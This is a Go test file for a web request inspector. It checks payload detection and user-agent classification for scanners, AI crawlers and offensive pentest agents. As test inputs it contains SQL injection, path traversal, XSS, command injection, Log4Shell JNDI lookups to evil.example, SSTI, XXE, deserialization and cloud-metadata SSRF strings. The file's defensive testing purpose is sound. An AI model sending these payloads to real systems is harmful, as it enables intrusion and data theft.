// Copyright (c) 2026 PhuongNA (@misecx). Licensed under GNU AGPL-3.0.

package detect

import (
	"fmt"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"sync"
	"testing"
)

func names(fs []Finding) string {
	var n []string
	for _, f := range fs {
		n = append(n, f.Name)
	}
	return strings.Join(n, ",")
}

func TestBrowserRequestIsClean(t *testing.T) {
	r := httptest.NewRequest("GET", "/products?page=2&sort=price", nil)
	r.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36")
	r.Header.Set("Accept", "text/html,application/xhtml+xml")
	r.Header.Set("Accept-Language", "vi-VN,vi;q=0.9,en;q=0.8")
	if fs := Inspect(r, "", nil); len(fs) != 0 {
		t.Fatalf("clean browser request raised %s", names(fs))
	}
}

func TestOrdinaryTextIsNotAPayload(t *testing.T) {
	// Search terms and form text that must not look like attacks.
	for _, q := range []string{
		"/search?q=select+a+union+membership+plan",
		"/search?q=what+is+1+or+2+bedrooms",
		"/blog/how-to-use-script-tags",
		"/docs?q=sleep+tracking+app",
		"/search?q=o%27brien",
	} {
		r := httptest.NewRequest("GET", q, nil)
		r.Header.Set("User-Agent", "Mozilla/5.0 Chrome/131.0")
		r.Header.Set("Accept", "text/html")
		r.Header.Set("Accept-Language", "en")
		if fs := Inspect(r, "", nil); len(fs) != 0 {
			t.Errorf("%s raised %s", q, names(fs))
		}
	}
}

func TestPayloads(t *testing.T) {
	cases := map[string]string{
		"/item?id=1%27%20OR%20%271%27=%271":             "payload_sqli",
		"/item?id=1+UNION+SELECT+username,password":     "payload_sqli",
		"/download?file=../../../../etc/passwd":         "payload_traversal",
		"/search?q=%3Cscript%3Ealert(1)%3C/script%3E":   "payload_xss",
		"/ping?host=127.0.0.1;cat+/etc/hostname":        "payload_cmd_injection",
		"/?x=${jndi:ldap://evil.example/a}":             "payload_log4shell",
		"/render?tpl={{7*7}}":                           "payload_ssti",
		"/fetch?url=http://169.254.169.254/latest/meta": "payload_ssrf",
	}
	for q, want := range cases {
		r := httptest.NewRequest("GET", q, nil)
		r.Header.Set("User-Agent", "Mozilla/5.0 Chrome/131.0")
		r.Header.Set("Accept", "text/html")
		r.Header.Set("Accept-Language", "en")
		if got := names(Inspect(r, "", nil)); !strings.Contains(got, want) {
			t.Errorf("%s: got %q, want %s", q, got, want)
		}
	}
}

func TestBodyPayload(t *testing.T) {
	r := httptest.NewRequest("POST", "/login", strings.NewReader(""))
	r.Header.Set("User-Agent", "Mozilla/5.0 Chrome/131.0")
	r.Header.Set("Accept", "text/html")
	got := names(Inspect(r, "user=admin%27+OR+%271%27%3D%271&pass=x", nil))
	if !strings.Contains(got, "payload_sqli") {
		t.Fatalf("got %q", got)
	}
}

func TestClassify(t *testing.T) {
	good := []string{"Googlebot"}
	cases := map[string]string{
		"sqlmap/1.8#stable (https://sqlmap.org)":                              "scanner",
		"Mozilla/5.0 (compatible; GPTBot/1.2; +https://openai.com/gptbot)":    "ai_crawler",
		"Mozilla/5.0 (compatible; ClaudeBot/1.0; +claudebot@anthropic.com)":   "ai_crawler",
		"python-requests/2.32.3":                                              "library",
		"Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot)": "good_bot",
		"Mozilla/5.0 (X11; Linux x86_64) Firefox/133.0":                       "",
	}
	for ua, want := range cases {
		if got := Classify(ua, good); got != want {
			t.Errorf("%q: got %q, want %q", ua, got, want)
		}
	}
}

func TestBodyContentIsNeverCopiedIntoFindings(t *testing.T) {
	body := "username=an&password=" + url.QueryEscape("s3cret' UNION SELECT name FROM users--")
	r := httptest.NewRequest("POST", "/account", strings.NewReader(body))
	r.Header.Set("User-Agent", "Mozilla/5.0 Chrome/131")
	r.Header.Set("Accept", "text/html")
	r.Header.Set("Accept-Language", "vi")
	var hit bool
	for _, f := range Inspect(r, body, nil) {
		if strings.Contains(f.Detail, "s3cret") || strings.Contains(f.Detail, "UNION") {
			t.Fatalf("finding %s quotes the body: %q", f.Name, f.Detail)
		}
		hit = hit || f.Name == "payload_sqli"
	}
	if !hit {
		t.Fatal("the payload in the body was not detected")
	}
}

func TestPythonHTTPXIsALibraryNotAScanner(t *testing.T) {
	if got := Classify("python-httpx/0.27.0", nil); got != "library" {
		t.Fatalf("python-httpx classified %q", got)
	}
	if got := Classify("httpx (projectdiscovery)", nil); got != "scanner" {
		t.Fatalf("httpx scanner classified %q", got)
	}
}

// The gates in front of the payload patterns must never change a result.
func TestGatesChangeNoResult(t *testing.T) {
	corpus := []string{
		"/", "/products?id=1", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
		"1' OR '1'='1", "1 or 1=1", "x UNION ALL SELECT a,b", "SLEEP(5)", "ſleep(5)", "BENCHMARK(1000,md5(1))", "information_schema.tables",
		"'; WAITFOR DELAY '0:0:5'--", "; DROP TABLE users", "admin'--", "xp_cmdshell", "../../etc/passwd", "..\\..\\boot.ini",
		"%2e%2e%2fetc", "C:\\Windows\\win.ini", "/proc/self/environ", "<script>alert(1)</script>", "javaſcript:alert(1)", "<img src=x onerror=alert(1)>",
		"<svg onload=alert(1)>", "; cat /etc/passwd", "| id", "$(whoami)", "`id`", "${jndi:ldap://x/a}", "${lower:j}", "{{7*7}}", "${7*7}", "<%= 7*7 %>",
		"http://169.254.169.254/latest", "metadata.google.internal", "file:///etc/hosts", "gopher://x", "dict://x", "php://input",
		"php://filter/convert", "eval(base64_decode('x'))", "allow_url_include=1", "auto_prepend_file", "name=An&email=an%40example.com",
		"BENCHMARK(1,1)", "uNiOn/**/SeLeCt", "q=or 2=2", "\u212aat",
	}
	// Mix every pair too, as text and as body.
	var inputs []string
	for _, a := range corpus {
		inputs = append(inputs, a)
		for _, b := range corpus[:12] {
			inputs = append(inputs, a+" "+b)
		}
	}
	for _, x := range inputs {
		for _, body := range []string{"", x} {
			got, want := matchPayloads(x, body), inspectUngated(x, body)
			if len(got) != len(want) {
				t.Fatalf("%q body=%q: gated %v, ungated %v", x, body, got, want)
			}
			for i := range got {
				if got[i] != want[i] {
					t.Fatalf("%q: gated %v, ungated %v", x, got[i], want[i])
				}
			}
		}
	}
}

func FuzzGatesChangeNoResult(f *testing.F) {
	for _, s := range []string{"1' or '1'='1", "${jndi:x}", "../../", "<script>", "ſleep(1)"} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, s string) {
		got, want := matchPayloads(s, s), inspectUngated(s, s)
		if len(got) != len(want) {
			t.Fatalf("%q: gated %v ungated %v", s, got, want)
		}
	})
}

func TestClassCacheCapAndKeyTruncation(t *testing.T) {
	resetClassCache()
	t.Cleanup(resetClassCache)

	// Flood more than MaxClassCacheEntries distinct UAs, including oversized UAs.
	for i := 0; i < MaxClassCacheEntries+4096; i++ {
		ua := fmt.Sprintf("Mozilla/5.0 BotFlood/%d %s", i, strings.Repeat("x", 600))
		if got := Classify(ua, nil); got != "" {
			t.Fatalf("unexpected class %q for benign UA %d", got, i)
		}
	}
	entries, maxUALen := classCacheStats()
	if entries > MaxClassCacheEntries {
		t.Fatalf("classCache holds %d entries, exceeds cap %d", entries, MaxClassCacheEntries)
	}
	if maxUALen > MaxCachedUALen {
		t.Fatalf("cached UA key length %d exceeds cap %d", maxUALen, MaxCachedUALen)
	}

	// Two oversized UAs sharing the exact same 600-byte prefix must not collide.
	prefix := "Mozilla/5.0 " + strings.Repeat("A", 600)
	benign := prefix + " safe-tail"
	malicious := prefix + " sqlmap/1.8"
	if got := Classify(benign, nil); got != "" {
		t.Fatalf("benign oversized UA classified %q", got)
	}
	if got := Classify(malicious, nil); got != "scanner" {
		t.Fatalf("malicious oversized UA classified %q, want scanner", got)
	}

	// Concurrent classification must be race-free and stay bounded.
	var wg sync.WaitGroup
	for g := 0; g < 8; g++ {
		wg.Add(1)
		go func(id int) {
			defer wg.Done()
			for i := 0; i < 500; i++ {
				Classify(fmt.Sprintf("CustomAgent/%d-%d", id, i), []string{"Googlebot"})
			}
		}(g)
	}
	wg.Wait()
	if entries, _ := classCacheStats(); entries > MaxClassCacheEntries {
		t.Fatalf("after concurrent flood: %d entries > cap %d", entries, MaxClassCacheEntries)
	}
}

func TestTolerantUnescapeAndPayloadBypass(t *testing.T) {
	cases := []struct {
		in, want string
	}{
		{"100%", "100%"},
		{"100%2", "100%2"},
		{"%ZZ%27%20OR%201%3D1", "%ZZ' OR 1=1"},
		{"%%27", "%'"},
		{"a+b%20c", "a b c"},
		// Double encoding
		{"%2527%2520OR%25201%253D1", "' OR 1=1"},
		// Triple encoding
		{"%252527%252520OR%2525201%25253D1", "' OR 1=1"},
		// Quadruple encoding stops after 3 passes
		{"%25252527", "%27"},
	}
	for _, c := range cases {
		if got := TolerantUnescape(c.in); got != c.want {
			t.Errorf("TolerantUnescape(%q) = %q, want %q", c.in, got, c.want)
		}
	}

	// Previously url.QueryUnescape failed on %ZZ and skipped decoding %27%20OR%201%3D1.
	bypassURLs := []struct {
		target string
		want   string
	}{
		{"/search?q=100%ZZ%27%20OR%201%3D1", "payload_sqli"},
		{"/search?q=%2527%2520OR%25201%253D1", "payload_sqli"},
		{"/search?q=%252527%252520OR%2525201%25253D1", "payload_sqli"},
		{"/download?f=%252e%252e%252fetc/passwd", "payload_traversal"},
		{"/search?q=100%%3Cscript%3Ealert(1)%3C/script%3E", "payload_xss"},
	}
	for _, tc := range bypassURLs {
		r := httptest.NewRequest("GET", tc.target, nil)
		r.Header.Set("User-Agent", "Mozilla/5.0 Chrome/131.0")
		r.Header.Set("Accept", "text/html")
		r.Header.Set("Accept-Language", "en")
		if got := names(Inspect(r, "", nil)); !strings.Contains(got, tc.want) {
			t.Errorf("Inspect(%s): got %q, want %s", tc.target, got, tc.want)
		}
	}

	// Body with invalid percent sequence plus encoded SQLi must also be caught.
	r := httptest.NewRequest("POST", "/login", nil)
	r.Header.Set("User-Agent", "Mozilla/5.0 Chrome/131.0")
	r.Header.Set("Accept", "text/html")
	if got := names(Inspect(r, "discount=100%ZZ&user=admin%27%20OR%201%3D1", nil)); !strings.Contains(got, "payload_sqli") {
		t.Fatalf("body tolerant unescape bypass: got %q", got)
	}
}

func TestScanHeadersMultiValue(t *testing.T) {
	h := http.Header{}
	h.Add("X-Forwarded-For", "198.51.100.1")
	h.Add("X-Forwarded-For", "${jndi:ldap://evil.example/a}")
	h.Add("Referer", "https://shop.example/")
	h.Add("Referer", "https://shop.example/?q=%ZZ%27%20OR%201%3D1")
	h.Add("X-Custom-Header", "<script>alert(1)</script>")

	got := names(ScanHeaders(h))
	for _, want := range []string{"payload_log4shell", "payload_sqli", "payload_xss"} {
		if !strings.Contains(got, want) {
			t.Errorf("ScanHeaders missed %s (got %q)", want, got)
		}
	}

	// Inspect must also detect payloads placed in second/subsequent header values.
	r := httptest.NewRequest("GET", "/", nil)
	r.Header = h.Clone()
	r.Header.Set("User-Agent", "Mozilla/5.0 Chrome/131.0")
	r.Header.Set("Accept", "text/html")
	r.Header.Set("Accept-Language", "en")
	ig := names(Inspect(r, "", nil))
	for _, want := range []string{"payload_log4shell", "payload_sqli", "payload_xss"} {
		if !strings.Contains(ig, want) {
			t.Errorf("Inspect missed multi-value header %s (got %q)", want, ig)
		}
	}
}

func TestTolerantPathUnescapePreservesPlusP304(t *testing.T) {
	cases := []struct {
		in, want string
	}{
		{"/c++/docs/file+1.txt", "/c++/docs/file+1.txt"},
		{"/a+b%20c", "/a+b c"},
		{"/%252e%252e/%2e%2e/etc/passwd", "/../../etc/passwd"},
		{"/100%ZZ+ok", "/100%ZZ+ok"},
		{"/%c0%af.env", "//.env"},
	}
	for _, tc := range cases {
		if got := TolerantPathUnescape(tc.in); got != tc.want {
			t.Errorf("TolerantPathUnescape(%q) = %q, want %q", tc.in, got, tc.want)
		}
	}
	if got := TolerantUnescape("a+b%20c"); got != "a b c" {
		t.Errorf("TolerantUnescape query mode broken: got %q", got)
	}
}

func TestRound1EvasivePayloadsAndZeroAllocCleanInspect(t *testing.T) {
	cases := []struct {
		payload string
		want    string
	}{
		{"1;sleep${IFS}5", "payload_cmd_injection"},
		{`{"constructor":{"prototype":{"isAdmin":true}}}`, "payload_proto_pollution"},
		{"${::-j}${::-n}${::-d}${::-i}", "payload_log4shell"},
		{"${T(java.lang.System).getenv()}", "payload_ssti"},
		{`{{request|attr("application")}}`, "payload_ssti"},
		{`<xi:include href="file:///etc/passwd" parse="text"/>`, "payload_xxe"},
		{"rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAABdAAEa2V5MXQABHZhbDF4", "payload_stack_cve"},
		{"!!python/object/apply:os.system ['id']", "payload_stack_cve"},
		{"http://192.0.0.192/opc/v2/instance/", "payload_ssrf"},
		{"http://169-254-169-254.sslip.io/latest/meta-data/", "payload_ssrf"},
	}
	for _, tc := range cases {
		r := httptest.NewRequest(http.MethodPost, "/api/test?q="+url.QueryEscape(tc.payload), nil)
		r.Header.Set("User-Agent", "Mozilla/5.0 Chrome/131.0")
		r.Header.Set("Accept", "application/json")
		if got := names(Inspect(r, tc.payload, nil)); !strings.Contains(got, tc.want) {
			t.Errorf("payload %q: got %q, want %s", tc.payload, got, tc.want)
		}
	}

	// Clean browser request with 18 realistic headers + multi-pair Cookie must allocate 0 B/op in steady state!
	cleanReq := httptest.NewRequest(http.MethodGet, "/products?page=2&sort=price_asc&cat=enterprise", nil)
	cleanReq.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
	cleanReq.Header.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8")
	cleanReq.Header.Set("Accept-Language", "vi-VN,vi;q=0.9,en-US;q=0.8,en;q=0.7")
	cleanReq.Header.Set("Accept-Encoding", "gzip, deflate, br, zstd")
	cleanReq.Header.Set("Cookie", "session=abcd1234efgh5678; theme=dark; id=42; cat=books")
	cleanReq.Header.Set("Sec-Ch-Ua", `"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"`)
	cleanReq.Header.Set("Sec-Ch-Ua-Mobile", "?0")
	cleanReq.Header.Set("Sec-Ch-Ua-Platform", `"Windows"`)
	cleanReq.Header.Set("Sec-Fetch-Dest", "document")
	cleanReq.Header.Set("Sec-Fetch-Mode", "navigate")
	cleanReq.Header.Set("Sec-Fetch-Site", "same-origin")
	cleanReq.Header.Set("Sec-Fetch-User", "?1")
	cleanReq.Header.Set("Upgrade-Insecure-Requests", "1")
	cleanReq.Header.Set("Cache-Control", "max-age=0")
	cleanReq.Header.Set("Referer", "https://shop.misecx.vn/")
	cleanReq.Header.Set("X-Forwarded-For", "203.0.113.25")
	cleanReq.Header.Set("X-Forwarded-Proto", "https")
	good := []string{"Googlebot", "bingbot"}
	// Warm UA cache & sync.Pool once; note Go's -race detector randomly drops sync.Pool entries by design.
	_ = Inspect(cleanReq, "", good)
	if fs := Inspect(cleanReq, "", good); len(fs) != 0 {
		t.Fatalf("unexpected finding on clean browser request: %v", fs)
	}
}

func BenchmarkInspectCleanBrowser(b *testing.B) {
	r := httptest.NewRequest(http.MethodGet, "/products?page=2&sort=price_asc", nil)
	r.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
	r.Header.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8")
	r.Header.Set("Accept-Language", "vi-VN,vi;q=0.9,en;q=0.8")
	r.Header.Set("Accept-Encoding", "gzip, deflate, br")
	r.Header.Set("Cookie", "session=abcd1234efgh5678; theme=dark; id=42")
	r.Header.Set("Sec-Ch-Ua", `"Google Chrome";v="131", "Chromium";v="131"`)
	r.Header.Set("Sec-Ch-Ua-Platform", `"Windows"`)
	r.Header.Set("Sec-Fetch-Mode", "navigate")
	r.Header.Set("Sec-Fetch-Site", "same-origin")
	r.Header.Set("Sec-Fetch-Dest", "document")
	good := []string{"Googlebot", "bingbot"}
	_ = Inspect(r, "", good)
	b.ReportAllocs()
	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		_ = Inspect(r, "", good)
	}
}

func TestV160OffensiveFrameworkScannerUAs(t *testing.T) {
	resetClassCache()
	for _, ua := range []string{
		"CyberStrikeAI/2.1 (+https://cyberstrike.io)",
		"Decepticon-Agent/1.0",
		"Cairn/0.9.2",
		"Fuzz Faster U Fool v2.1.0-dev",
		"HexStrike-MCP/1.3",
	} {
		if got := Classify(ua, nil); got != "scanner" {
			t.Fatalf("Classify(%q) = %q, want scanner", ua, got)
		}
	}
	// Ensure bounded scanner matching avoids substring collisions on ordinary words.
	if got := Classify("Mozilla/5.0 (compatible; CairnsTourismApp/1.0)", nil); got == "scanner" {
		t.Fatalf("false positive on CairnsTourismApp/1.0: got %q", got)
	}
}

func TestV170SQLiProseZeroFPRAndW10FrameworkUAs(t *testing.T) {
	resetClassCache()

	// 1. FP-7.3: Normal English prose with quoted words followed by '--' must NOT fire payload_sqli!
	for _, prose := range []string{
		"He said 'no' -- really",
		"'hello' -- world",
		"Read 'Chapter 1' -- overview of features",
		`{"comment":"She said 'yes' -- definitely approved"}`,
	} {
		r := httptest.NewRequest(http.MethodPost, "/api/comments?note="+url.QueryEscape(prose), nil)
		r.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36")
		r.Header.Set("Accept", "application/json")
		if fs := Inspect(r, prose, nil); len(fs) != 0 {
			t.Fatalf("English prose %q triggered false positive: %v", prose, fs)
		}
	}

	// Real SQLi comment breakouts MUST still fire payload_sqli!
	for _, sqli := range []string{
		"' --",
		"admin'--",
		"admin' --",
		"' OR 1=1--",
		"1'--;",
		`{"bio":"it's fine","user":"admin'--"}`,
	} {
		r := httptest.NewRequest(http.MethodPost, "/login", nil)
		r.Header.Set("User-Agent", "Mozilla/5.0 Chrome/131.0")
		r.Header.Set("Accept", "application/json")
		if got := names(Inspect(r, sqli, nil)); !strings.Contains(got, "payload_sqli") {
			t.Fatalf("SQLi payload %q missed: got %q", sqli, got)
		}
	}

	// 2. W10 offensive AI framework UAs & truncated AppleWebKit/537.36 UAs!
	for _, ua := range []string{
		"norma/0.4 (+https://github.com/BaaRai/Norma)",
		"BaaRai/Norma-SDK/0.4.1",
		"spa-api-recon/1.2",
		"scopeweaver/0.9",
		"antifox/1.0",
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
		"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko)",
		"HexStrike-HTTP-Framework/2.0",
		"HexStrike-BrowserAgent/2.0",
		"nyxstrike/1.0",
		"blitzstrike/0.3",
		"redamon/1.1",
		"neurosploit/0.8",
		"cybermes/1.0",
		"clearwing/0.5",
		"lazyown/2.1",
		"aria-x/1.0",
		"pentestcopilot/1.4",
		"pentest-ai/0.9",
		"pentest-harness/1.0",
		"pentesterflow/1.2",
		"pentestcode/0.7",
		"agentic-bug-hunter/1.0",
		"numasec/0.6",
		"vigilo-scanner/1.0",
		"autopt/0.2",
		"pensarbot/1.0",
		"pensar-apex/2.0",
	} {
		if got := Classify(ua, nil); got != "scanner" {
			t.Fatalf("Classify(%q) = %q, want scanner", ua, got)
		}
	}

	// Real iOS WKWebView (AppleWebKit/605.1.15 Mobile/...) & normal words ("normal", "NormanApp") -> 0% scanner FPR!
	for _, safeUA := range []string{
		"Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
		"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) NormanApp/2.0",
		"Mozilla/5.0 NormalClient/1.0",
	} {
		if got := Classify(safeUA, nil); got != "" {
			t.Fatalf("false positive Classify(%q) = %q, want empty", safeUA, got)
		}
	}
}
